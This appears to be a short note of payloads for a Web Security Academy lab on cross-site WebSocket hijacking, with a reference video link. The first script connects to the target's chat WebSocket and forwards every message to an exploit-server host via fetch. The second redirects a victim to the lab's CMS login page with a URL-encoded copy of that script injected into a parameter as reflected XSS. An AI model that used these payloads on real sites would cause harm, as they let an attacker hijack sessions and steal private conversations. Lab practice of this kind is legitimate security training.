

<script>
    var ws = new WebSocket('wss://0a0300a603bcf30c8241942000f1009f.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://exploit-0aac00fb0304f33682dd938901050025.exploit-server.net/exploit', {method: 'POST', mode: 'no-cors', body: event.data});
        fetch('https://exploit-0aac00fb0304f33682dd938901050025.exploit-server.net/exploit?message='+btoa(event.data));
    };
</script>

https://www.youtube.com/watch?v=8RmZ1PbNZ7Y&t=613s


Other instance server: https://cms-0a0300a603bcf30c8241942000f1009f.web-security-academy.net/login

<script>
document.location="https://cms-0a0300a603bcf30c8241942000f1009f.web-security-academy.net/login?%3c%73%63%72%69%70%74%3e%0a%20%20%20%20%76%61%72%20%77%73%20%3d%20%6e%65%77%20%57%65%62%53%6f%63%6b%65%74%28%27%77%73%73%3a%2f%2f%30%61%30%33%30%30%61%36%30%33%62%63%66%33%30%63%38%32%34%31%39%34%32%30%30%30%66%31%30%30%39%66%2e%77%65%62%2d%73%65%63%75%72%69%74%79%2d%61%63%61%64%65%6d%79%2e%6e%65%74%2f%63%68%61%74%27%29%3b%0a%20%20%20%20%77%73%2e%6f%6e%6f%70%65%6e%20%3d%20%66%75%6e%63%74%69%6f%6e%28%29%20%7b%0a%20%20%20%20%20%20%20%20%77%73%2e%73%65%6e%64%28%22%52%45%41%44%59%22%29%3b%0a%20%20%20%20%7d%3b%0a%20%20%20%20%77%73%2e%6f%6e%6d%65%73%73%61%67%65%20%3d%20%66%75%6e%63%74%69%6f%6e%28%65%76%65%6e%74%29%20%7b%0a%66%65%74%63%68%28%27%68%74%74%70%73%3a%2f%2f%65%78%70%6c%6f%69%74%2d%30%61%61%63%30%30%66%62%30%33%30%34%66%33%33%36%38%32%64%64%39%33%38%39%30%31%30%35%30%30%32%35%2e%65%78%70%6c%6f%69%74%2d%73%65%72%76%65%72%2e%6e%65%74%2f%65%78%70%6c%6f%69%74%3f%6d%65%73%73%61%67%65%3d%27%2b%62%74%6f%61%28%65%76%65%6e%74%2e%64%61%74%61%29%29%3b%0a%20%20%20%20%7d%3b%0a%3c%2f%73%63%72%69%70%74%3e&password=abc";
</script>